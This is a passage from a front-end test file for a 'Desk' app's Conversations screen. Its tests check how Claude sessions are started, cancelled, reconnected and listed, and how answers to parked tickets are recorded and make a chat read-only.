    expect(screen.getByRole('status').textContent).toBe('Starting Claude in studia-web… (ops@studia.example)');
    await act(async () => { fireEvent.click(screen.getByRole('button', { name: 'Cancel start' })); });
    expect(calls(p.get)).toEqual([['DELETE', `/api/sessions/${ID}`, null]]);
    expect(go).toHaveBeenCalledWith('/conversations');
  });

  it('AC7 Claude exiting 1 shows its stderr tail as written, with Start again and Open in Terminal', async () => {
    const p = await panel();
    const exit = { code: 1, stderr: 'Error: 529 overloaded_error\nAPI Error: Overloaded' };
    await p.frame({ type: 'state', state: 'exited', exit, handedOffAt: null });
    const box = document.querySelector('[data-exited]');
    expect(box.firstChild.textContent).toBe('Claude stopped unexpectedly (exit 1). Last message:');
    expect(box.querySelector('pre').textContent).toBe(exit.stderr);
    fireEvent.click(within(box).getByRole('button', { name: 'Start again' }));
    expect(p.go).toHaveBeenCalledWith('/conversations/start/studia__studia-web/SV-3844');
    await act(async () => { fireEvent.click(within(box).getByRole('button', { name: 'Open in Terminal' })); });
    expect(calls(p.get).at(-1)).toEqual(['POST', `/api/sessions/${ID}/handoff`, { target: 'terminal' }]);
  });

  it('AC8 a lost connection says the server restarted, with Reconnect and Open in Terminal', async () => {
    const p = await panel({ frames: recorded() });
    await p.drop();
    const box = document.querySelector('[data-lost]');
    expect(box.firstChild.textContent).toBe("Desk's server restarted, so this view lost the live connection. The session itself may still be running.");
    expect(within(box).getAllByRole('button').map((b) => b.textContent)).toEqual(['Reconnect', 'Open in Terminal']);
    expect([p.list.length, p.list[0].closed]).toEqual([1, true]);
    fireEvent.click(within(box).getByRole('button', { name: 'Reconnect' }));
    expect(p.list.length).toBe(2);
    await p.emit('backfill', { item: { ...ITEM, turns: 1 }, quotes: QUOTES, frames: [] });
    expect(document.querySelector('[data-lost]')).toBeNull();
    expect(screen.getByText("Desk's server restarted since the earlier messages, so they aren't shown here. Claude still has them.")).toBeTruthy();
  });

  it('DS-1882 AC2 AC3 a conversation that is over and lost its messages offers Reconnect, and nothing that writes', async () => {
    const recorded = { at: HANDED, by: 'you', line: 'recorded', resumesAt: null };
    for (const more of [{ recorded }, { state: 'ended', handedOffAt: HANDED }, { state: 'ended', endedAt: HANDED }]) {
      const p = await panel({ item: { ...ITEM, ...more } });
      await p.drop();
      const box = document.querySelector('[data-lost]');
      expect([box.firstChild.textContent, within(box).getAllByRole('button').map((b) => b.textContent)]).toEqual(["Desk's server didn't answer, so some messages may be missing here.", ['Reconnect']]);
      fireEvent.click(within(box).getByRole('button', { name: 'Reconnect' }));
      expect(p.list.length).toBe(2);
      cleanup();
    }
  });
});

describe('recording the answer from a conversation', () => {
  const ID = 'd'.repeat(32);
  const ITEM = { id: ID, purpose: 'park', repo: 'studia__studia-web', ticket: 'SV-3844', state: 'waiting', turns: 1, subscription: 'ops@studia.example',
    startedAt: new Date(NOW - 60000).toISOString(), lastActiveAt: new Date(NOW).toISOString(), endedAt: null, exit: null, handedOffAt: null, recorded: null };
  const REPLY = 'Use teal: the brand sheet names it for the hero.';
  const LINE = 'studia-web SV-3844: answer recorded and requeued; the next pass can spawn it.';
  const RESUMES = new Date(2026, 10, 29, 10, 17).toISOString();
  const READ_ONLY = "The worker resumes in this folder at 10:17, so this conversation is now read-only. Two sessions writing in one worktree would undo each other's work. You can still read and copy everything here.";
  const HELP = "Don't paste tokens or passwords. This text is saved and passed on as written.";
  const reply = { type: 'assistant', messageId: 'msg_1', content: [{ type: 'text', text: REPLY }] };
  function events() {
    const list = [];
    class Events {
      constructor(url) { this.url = url; this.on = {}; list.push(this); }
      addEventListener(name, f) { this.on[name] = f; }
      close() {}
    }
    return { Events, emit: (event, data) => act(() => { list.at(-1).on[event]?.({ data: JSON.stringify(data) }); }) };
  }
  // The record route answering `answer` ({ status, body }), and every other session route as it does.
  function talk(answer) {
    return vi.fn(async (url) => {
      if (url.endsWith('/record')) return json(answer.body, answer.status);
      if (url.endsWith('/messages')) return json({ id: ID, state: 'running' }, 202);
      return json({ error: { code: 'not_found' } }, 404);
    });
  }
  async function panel({ item = ITEM, frames = [reply], get = talk({ status: 200, body: {} }) } = {}) {
    const ev = events();
    render(<Conversation c={item} name="studia-web" get={get} go={vi.fn()} Events={ev.Events} />);
    await ev.emit('backfill', { item, quotes: [], frames });
    return { ...ev, get };
  }
  const bar = () => document.querySelector('[data-outcome-bar]');
  const field = () => within(bar()).getByRole('textbox', { name: 'Record this as the answer to SV-3844?' });
  const recordCalls = (get) => get.mock.calls.filter(([url]) => url.endsWith('/record')).map(([url, init]) => [url, JSON.parse(init.body)]);

  it('AC1 AC2 Record answer records the drafted answer, and the composer gives way to the read-only note', async () => {
    const recorded = { at: new Date(2026, 10, 29, 10, 14).toISOString(), by: 'you', line: LINE, resumesAt: RESUMES };
    const p = await panel({ get: talk({ status: 200, body: { exit: 0, stdout: `${LINE}\n`, stderr: '', recorded } }) });
    expect(field().value).toBe(REPLY);
    await act(async () => { fireEvent.click(within(bar()).getByRole('button', { name: 'Record answer' })); });
    expect(recordCalls(p.get)).toEqual([[`/api/sessions/${ID}/record`, { text: REPLY }]]);
    expect(document.querySelector('[data-read-only]').textContent).toBe(READ_ONLY);
    expect(screen.queryByRole('textbox', { name: 'Message to Claude' })).toBeNull();
    expect(bar()).toBeNull();
    expect(screen.queryByRole('button', { name: 'Hand off ↗' })).toBeNull();
    const note = document.querySelector('[data-recorded="you"]');
    expect(note.firstChild.textContent).toBe('✓ Recorded at 10:14: answer SV-3844.');
    expect(note.querySelector('[data-record-line]').textContent).toBe(LINE);
  });

  it('AC5 the drafted answer carries the secrets helper, and what Ben types is what is recorded', async () => {
    const p = await panel({ get: talk({ status: 200, body: { exit: 0, stdout: `${LINE}\n`, stderr: '', recorded: { at: new Date(NOW).toISOString(), by: 'you', line: LINE, resumesAt: RESUMES } } }) });
    expect(within(bar()).getByText(HELP)).toBeTruthy();
    expect(document.getElementById(field().getAttribute('aria-describedby')).textContent).toBe(HELP);
    fireEvent.change(field(), { target: { value: 'Teal, and keep the grey for dark mode.' } });
    // A later reply does not overwrite what he typed.
    await p.emit('frame', { type: 'assistant', messageId: 'msg_2', content: [{ type: 'text', text: 'Anything else?' }] });
    expect(field().value).toBe('Teal, and keep the grey for dark mode.');
    await act(async () => { fireEvent.click(within(bar()).getByRole('button', { name: 'Record answer' })); });
    expect(recordCalls(p.get)).toEqual([[`/api/sessions/${ID}/record`, { text: 'Teal, and keep the grey for dark mode.' }]]);
  });

  it('AC6 a refusal (exit 11) shows as written, the chat stays live and the draft is kept', async () => {
    const refusal = 'needs-you: SV-3844 is not parked any more, so nothing was recorded.';
    await panel({ get: talk({ status: 409, body: { exit: 11, stdout: '', stderr: `${refusal}\n` } }) });
    fireEvent.change(field(), { target: { value: 'Teal.' } });
    await act(async () => { fireEvent.click(within(bar()).getByRole('button', { name: 'Record answer' })); });
    const alert = bar().querySelector('[data-record-outcome="refused"]');
    expect([...alert.children].map((e) => e.textContent)).toEqual(["Desk didn't record that", refusal]);
    expect(field().value).toBe('Teal.');
    expect(screen.getByRole('textbox', { name: 'Message to Claude' })).toBeTruthy();
    expect(document.querySelector('[data-read-only]')).toBeNull();
  });

  it('AC3 AC4 the session recording the answer itself turns the chat read-only, and says what it recorded and when', async () => {
    const p = await panel();
    const at = new Date(2026, 10, 29, 10, 31).toISOString();
    await p.emit('frame', { type: 'state', state: 'running', exit: null, handedOffAt: null, recorded: { at, by: 'session', line: LINE, resumesAt: null } });
    expect(document.querySelector('[data-read-only]').textContent).toBe(READ_ONLY.replace('at 10:17', 'at the next pass'));
    expect(screen.queryByRole('textbox', { name: 'Message to Claude' })).toBeNull();
    expect(bar()).toBeNull();
    // Its turn still runs until it ends, so Stop stays; once ended, it goes.
    expect(screen.getByRole('button', { name: 'Stop' })).toBeTruthy();
    await p.emit('frame', { type: 'state', state: 'ended', exit: null, handedOffAt: null, recorded: { at, by: 'session', line: LINE, resumesAt: RESUMES } });
    expect(document.querySelector('[data-read-only]').textContent).toBe(READ_ONLY);
    expect(screen.queryByRole('button', { name: 'Stop' })).toBeNull();
    const note = document.querySelector('[data-recorded="session"]');
    expect([...note.children].map((e) => e.textContent)).toEqual(['✓ The session recorded:', LINE, 'at 10:31.']);
  });

  it('AC2 a record a live batch session must requeue shows its message to pass on, and the note says so', async () => {
    const message = 'MESSAGE studia-web-loop: SV-3844 was answered through desk-needs-you: requeue it.';
    const recorded = { at: new Date(2026, 10, 29, 10, 14).toISOString(), by: 'you', line: LINE, message, resumesAt: null };
    await panel({ get: talk({ status: 200, body: { exit: 0, stdout: `${LINE}\n${message}\n`, stderr: '', recorded } }) });
    await act(async () => { fireEvent.click(within(bar()).getByRole('button', { name: 'Record answer' })); });
    const box = document.querySelector('[data-recorded="you"] [data-message]');
    expect(box.querySelector('pre').textContent).toBe(message);
    expect(within(box).getByRole('button', { name: 'Copy message' })).toBeTruthy();
    expect(document.querySelector('[data-read-only]').textContent).toBe(READ_ONLY.replace('at 10:17', "once its batch's session is passed the message above"));
  });

  it('offers no outcome bar on a conversation that is not about a park, nor before Claude has replied', async () => {
    await panel({ item: { ...ITEM, purpose: 'ticket' } });
    expect(bar()).toBeNull();
    cleanup();
    await panel({ frames: [] });
    expect(bar()).toBeNull();
  });

  it('Record answer waits while Claude is working', async () => {
    const p = await panel();
    await p.emit('frame', { type: 'state', state: 'running', exit: null, handedOffAt: null, recorded: null });
    expect(within(bar()).getByRole('button', { name: 'Record answer' }).disabled).toBe(true);
    expect(within(bar()).getByText('Claude is still working: record once this turn ends.')).toBeTruthy();
  });
});

describe('the Conversations list', () => {
  const at = (h, m = 0, day = 29) => new Date(2026, 10, day, h, m).toISOString();
  const ITEMS = [
    { id: '1'.repeat(32), repo: 'studia__desk-skills', ticket: 'DS-606', state: 'ended', startedAt: at(9), lastActiveAt: at(9, 40), endedAt: at(9, 40) },
    { id: '2'.repeat(32), repo: 'studia__studia-web', ticket: 'SV-3844', state: 'waiting', startedAt: at(9, 48), lastActiveAt: at(9, 55), endedAt: null },
    { id: '3'.repeat(32), repo: 'studia__desk-skills', ticket: 'DS-500', state: 'ended', startedAt: at(9, 0, 27), lastActiveAt: at(10, 0, 27), endedAt: at(10, 0, 27) },
  ];

  it('AC11 ⌘4 opens Conversations: live first, then ended today, then earlier, and the sidebar lists Conversations ⌘4', async () => {
    window.innerWidth = 1440;
    const s = stubServer(snapshot());
    const base = s.get.getMockImplementation();
    s.get.mockImplementation(async (url, init) => (url === '/api/sessions' ? json({ items: ITEMS }) : base(url, init)));
    render(<App deps={{ get: s.get, Events: s.Events, store: undefined, routes: { inbox: () => <p>Inbox page</p>, conversations: Conversations } }} />);
    // The window opens on `/`, the frame's holder, as frame.test.jsx's do.
    await screen.findByText(/^As of /);
    const item = screen.getByRole('button', { name: /^Conversations/ });
    expect(item.title).toBe('Conversations ⌘4');
    await act(async () => { fireEvent.keyDown(window, { key: '4', metaKey: true }); });
    const nav = await screen.findByRole('navigation', { name: 'Conversations' });
    expect([...nav.querySelectorAll('section')].map((g) => [g.getAttribute('aria-label'), [...g.querySelectorAll('[data-conversation]')].map((b) => b.textContent)]))
      .toEqual([['Live', ['SV-3844 · studia-web● Your turn · 12m']], ['Ended today', ['DS-606 · desk-skills✓ ended 09:40']], ['Earlier', ['DS-500 · desk-skills✓ ended 27 Nov 10:00']]]);
  });

  // DS-1882: the screen itself, its sessions and its Inbox list answered by the test.
  const INBOX_ITEM = { id: 'studia-web:SV-3844:parked', kind: 'parked', repo: 'studia-web', batch: 'studia-web', key: 'SV-3844', ticket: 'SV-3844', since: at(8), question: 'Which colour does the hero use?\nThe brand sheet names two.', actions: [] };
  class Quiet { constructor() { this.on = {}; Quiet.last = this; } addEventListener(name, f) { this.on[name] = f; } close() {} }
  async function list({ path = '/conversations', items = ITEMS, inbox = [INBOX_ITEM], status = 200 } = {}) {
    client.clear();
    const s = { status, inbox, items };
    s.get = vi.fn(async (url) => (url === '/api/sessions' ? json({ items: s.items }, s.status)
      : url === '/api/inbox' ? (s.inbox ? json({ items: s.inbox }) : json({}, 500)) : json({}, 404)));
    s.go = vi.fn();
    const ui = (p, snap = snapshot()) => <Conversations path={p} go={s.go} snapshot={snap} get={s.get} routes={{ inbox: () => null, conversations: Conversations }} Events={Quiet} />;
    const { rerender } = render(ui(path));
    await act(async () => {});
    s.show = async (p, snap) => { rerender(ui(p, snap)); await act(async () => {}); };
    return s;
  }
  const LIVE = ITEMS[1].id;
  const origin = () => document.querySelector('[data-origin]');
  const blank = () => { const b = document.querySelector('[data-blank]'); return b && [within(b).getByRole('heading').textContent, within(b).queryByRole('button')?.textContent ?? null]; };

  it('DS-1882 AC1 a conversation opened from an item keeps its question, whose it is and the way back to it', async () => {
    const s = await list({ path: `/conversations/${LIVE}/from/${encodeURIComponent(INBOX_ITEM.id)}` });
    expect(origin().dataset.origin).toBe('listed');
    expect(origin().querySelector('[data-origin-question]').textContent).toBe(INBOX_ITEM.question);
    expect(within(origin()).getByText('studia-web · parked · waited 2h 0m')).toBeTruthy();
    expect(document.querySelector('[data-owner]').textContent).toContain('studia/studia-web');
    fireEvent.click(within(origin()).getByRole('button', { name: 'Back to item' }));
    expect(s.go).toHaveBeenCalledWith(`/inbox/${encodeURIComponent(INBOX_ITEM.id)}`);
    // Once the Inbox stops listing it, the question last shown stays, with no way back to an item that has gone.
    s.inbox = [];
    await s.show(`/conversations/${LIVE}/from/${encodeURIComponent(INBOX_ITEM.id)}`, { ...snapshot(), inbox: { at: at(10, 1), count: 0 } });
    await waitFor(() => expect(origin().dataset.origin).toBe('left'));
    expect([origin().querySelector('[data-origin-question]').textContent, within(origin()).queryByRole('button')]).toEqual([INBOX_ITEM.question, null]);
  });

  it('DS-1882 AC1 once its answer is recorded, the item no longer reads as needing one, though the Inbox still lists it', async () => {
    const recorded = { at: at(9, 59), by: 'you', line: 'recorded', resumesAt: null };
    await list({ path: `/conversations/${LIVE}`, items: ITEMS.map((c) => (c.id === LIVE ? { ...c, recorded } : c)) });
    expect([origin().dataset.origin, origin().querySelector('span').textContent]).toEqual(['listed', 'Answered here']);
    expect(document.querySelector(`[data-conversation="${LIVE}"]`).textContent).toBe('SV-3844 · studia-web● Read-only · 12m');
  });

  it('DS-1882 AC1 a ticket parked again after its answer here reads as a new question, still to answer', async () => {
    const recorded = { at: at(9, 30), by: 'you', line: 'recorded', resumesAt: null };
    await list({ path: `/conversations/${LIVE}`, items: ITEMS.map((c) => (c.id === LIVE ? { ...c, recorded } : c)), inbox: [{ ...INBOX_ITEM, since: at(9, 45), question: 'And in dark mode?' }] });
    expect([origin().querySelector('span').textContent, origin().querySelector('[data-origin-question]').textContent]).toEqual(['Needs your answer', 'And in dark mode?']);
    expect(within(origin()).getByText('studia-web · parked · waited 15m')).toBeTruthy();
  });

  it('DS-1882 AC1 a conversation reopened from the list keeps the item it was started from: ended, about no ticket, or its ticket\'s second item', async () => {
    const push = { ...INBOX_ITEM, id: 'desk-skills:base:base-push', kind: 'base-push', repo: 'desk-skills', key: 'base', ticket: null, question: 'Push the base?' };
    const second = { ...INBOX_ITEM, id: 'studia-web:SV-3844:pr', kind: 'pr', question: 'Merge it?' };
    const noTicket = { ...ITEMS[1], id: '6'.repeat(32), repo: 'studia__desk-skills', ticket: null };
    const handed = { ...ITEMS[1], id: '7'.repeat(32), state: 'ended', endedAt: at(9, 50), handedOffAt: at(9, 50) };
    localStorage.setItem('desk:conversation-items', JSON.stringify([[noTicket.id, push.id], [handed.id, INBOX_ITEM.id], [LIVE, second.id]]));
    for (const [id, question] of [[noTicket.id, push.question], [handed.id, INBOX_ITEM.question], [LIVE, second.question]]) {
      await list({ path: `/conversations/${id}`, items: [...ITEMS, noTicket, handed], inbox: [INBOX_ITEM, second, push] });
      expect([origin().querySelector('[data-origin-question]').textContent, !!within(origin()).getByRole('button', { name: 'Back to item' })]).toEqual([question, true]);
      cleanup();
    }
    localStorage.removeItem('desk:conversation-items');
  });

  it('DS-1882 AC1 an item the Inbox no longer lists is not called answered, as it may only be put off', async () => {
    await list({ path: `/conversations/${LIVE}/from/${encodeURIComponent(INBOX_ITEM.id)}`, inbox: [] });
    expect([origin().dataset.origin, origin().querySelector('p').textContent]).toEqual(['left', 'It was answered, settled or put off since this conversation started.']);
  });

  it('DS-1882 AC1 a conversation opened from the list finds its ticket\'s item, and never one of another repo', async () => {
    await list({ path: `/conversations/${LIVE}` });
    expect(origin().querySelector('[data-origin-question]').textContent).toBe(INBOX_ITEM.question);
    cleanup();
    await list({ path: `/conversations/${LIVE}`, inbox: [{ ...INBOX_ITEM, repo: 'desk-skills' }] });
    expect(origin()).toBeNull();
  });

  it('DS-1882 AC3 an Inbox item that could not be read says so, with Try again', async () => {
    const s = await list({ path: `/conversations/${LIVE}/from/${encodeURIComponent(INBOX_ITEM.id)}`, inbox: null });
    expect(origin().dataset.origin).toBe('failed');
    s.inbox = [INBOX_ITEM];
    await act(async () => { fireEvent.click(within(origin()).getByRole('button', { name: 'Try again' })); });
    await waitFor(() => expect(origin().dataset.origin).toBe('listed'));
  });

  it('DS-1882 AC3 with nothing to draw the pane says why, with one way on', async () => {
    await list();
    expect(blank()).toEqual(['Choose a conversation', null]);
    cleanup();
    const none = await list({ items: [] });
    expect(blank()).toEqual(['No conversations yet', 'Go to Inbox']);
    fireEvent.click(screen.getByRole('button', { name: 'Go to Inbox' }));
    expect(none.go).toHaveBeenCalledWith('/inbox');
    cleanup();
    const gone = await list({ path: `/conversations/${'9'.repeat(32)}` });
    expect(blank()).toEqual(["This conversation isn't in the list", 'See all conversations']);
    fireEvent.click(screen.getByRole('button', { name: 'See all conversations' }));
    expect(gone.go).toHaveBeenCalledWith('/conversations');
    cleanup();
    const failed = await list({ status: 500 });
    expect(blank()).toEqual(["Conversations couldn't be read", 'Try again']);
    failed.status = 200;
    await act(async () => { fireEvent.click(screen.getByRole('button', { name: 'Try again' })); });
    expect(blank()).toEqual(['Choose a conversation', null]);
  });

  it('DS-1882 AC3 a conversation just started is not called gone before the list is read again', async () => {
    const s = await list();
    const id = '5'.repeat(32);
    let answer;
    s.get.mockImplementation((url) => (url === '/api/sessions' ? new Promise((r) => { answer = r; }) : Promise.resolve(json({ items: [] }))));
    await s.show(`/conversations/${id}`);
    expect(blank()).toBeNull();
    await act(async () => { answer(json({ items: [...ITEMS, { ...ITEMS[1], id }] })); });
    expect([blank(), !!document.querySelector('[data-conversation-panel]')]).toEqual([null, true]);
  });

  it('DS-1882 AC3 a conversation just started whose list read fails offers Try again, and is never called gone', async () => {
    const s = await list();
    const id = '5'.repeat(32);
    s.status = 500;
    await s.show(`/conversations/${id}`);
    expect(blank()).toEqual(["Conversations couldn't be read", 'Try again']);
    s.status = 200;
    s.items = [...ITEMS, { ...ITEMS[1], id }];
    await act(async () => { fireEvent.click(within(document.querySelector('[data-blank]')).getByRole('button', { name: 'Try again' })); });
    expect([blank(), !!document.querySelector('[data-conversation-panel]')]).toEqual([null, true]);
  });

  it('orders each group newest first', () => {
    const g = grouped([...ITEMS, { ...ITEMS[1], id: '4'.repeat(32), startedAt: at(9, 50) }], NOW);
    expect(g.live.map((c) => c.id[0])).toEqual(['4', '2']);
  });
});
